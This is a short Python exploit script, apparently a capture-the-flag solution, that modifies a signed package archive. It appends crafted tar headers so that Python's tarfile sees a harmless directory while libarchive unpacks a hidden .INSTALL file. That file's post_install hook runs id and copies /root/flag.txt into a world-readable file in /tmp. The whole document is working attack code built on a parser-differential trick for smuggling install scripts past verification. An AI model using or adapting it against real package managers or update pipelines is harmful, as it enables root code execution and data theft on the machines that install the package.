# usage: dirslash.py <signed alpha-utils .pkg.tar.xz> <out.pkg.tar.xz>
# tarfile: AREGTYPE whose header name ends in "/" is a DIRECTORY (data not skipped), and the
# GNU L longname renames it to ".INSTALL" -> unlisted dir, allowed.
# libarchive: trailing-slash rule is applied to the FINAL name ".INSTALL" -> regular file,
# its 512 data bytes (a dir header tarfile parses next) become .INSTALL.
import lzma, sys
src, out = sys.argv[1:3]
def hdr(name, typ, size, magic=b"ustar\x0000"):
    h = bytearray(512)
    h[0:len(name)] = name
    h[100:108] = b"0000644\0"; h[108:116] = b"0000000\0"; h[116:124] = b"0000000\0"
    h[124:136] = b"%011o\0" % size; h[136:148] = b"00000000000\0"
    h[156:157] = typ; h[257:265] = magic
    h[148:156] = b" " * 8
    h[148:156] = b"%06o\0 " % sum(h)
    return bytes(h)
raw = lzma.decompress(open(src, "rb").read())
# cut at the end-of-archive marker: last non-zero byte rounded up to 512
end = len(raw.rstrip(b"\0")); end += -end % 512; raw = raw[:end]
script = b"\npost_install(){ id>/tmp/neg_pwned.id;cp /root/flag.txt /tmp/neg_pwned;chmod 644 /tmp/neg_pwned;}\n#"
assert len(script) < 100
longname = b".INSTALL\0"
raw += hdr(b"././@LongLink", b"L", len(longname)) + longname.ljust(512, b"\0")
raw += hdr(b"x/", b"\0", 512)            # tarfile: dir "x" (no data); libarchive: file
raw += hdr(script, b"5", 0)              # tarfile: a dir with a funny name; libarchive: data
raw += b"\0" * 1024
open(out, "wb").write(lzma.compress(raw, format=lzma.FORMAT_XZ))
